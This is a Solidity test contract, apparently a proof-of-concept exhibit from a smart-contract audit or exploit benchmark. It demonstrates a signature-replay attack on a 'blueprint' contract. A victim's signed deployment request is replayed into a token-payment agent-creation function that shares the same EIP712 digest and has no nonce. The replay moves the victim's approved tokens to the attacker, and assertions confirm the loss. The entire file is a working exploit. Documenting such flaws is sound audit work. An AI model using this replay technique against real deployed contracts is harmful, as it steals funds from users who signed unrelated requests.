// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_432_L04b1b2_r3 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant COST = 100e18;

    address victim;

    function _setupOwnerAndPayment() private {
        blueprint.transferOwnership(ATTACKER);

        vm.startPrank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        vm.stopPrank();
    }

    function _fundAndApproveVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signDeployment(bytes32 projectId, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);
        _impact("victim_loss", COST);
        _impact("attacker_gain", COST);

        _setupOwnerAndPayment();
        _fundAndApproveVictim();

        bytes32 projectId = keccak256("replay-project");
        string memory proposal = "proposal";
        string memory url = "server";
        bytes memory sig = _signDeployment(projectId, proposal, url);

        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);
        uint256 victimBefore = mockToken.balanceOf(victim);

        // Replay the victim's deployment-request signature into the token-payment
        // agent-creation path, which shares the same EIP712 digest and has no nonce.
        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(
            projectId, proposal, address(0), url, address(mockToken), sig
        );

        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);
        uint256 victimAfter = mockToken.balanceOf(victim);

        uint256 victimDelta = victimBefore - victimAfter;
        uint256 attackerDelta = attackerAfter - attackerBefore;

        assertEq(victimDelta, COST, "victim did not lose exact fee");
        assertEq(attackerDelta, COST, "attacker did not gain exact fee");
        assertEq(victimDelta, attackerDelta, "loss/gain mismatch");
    }
}
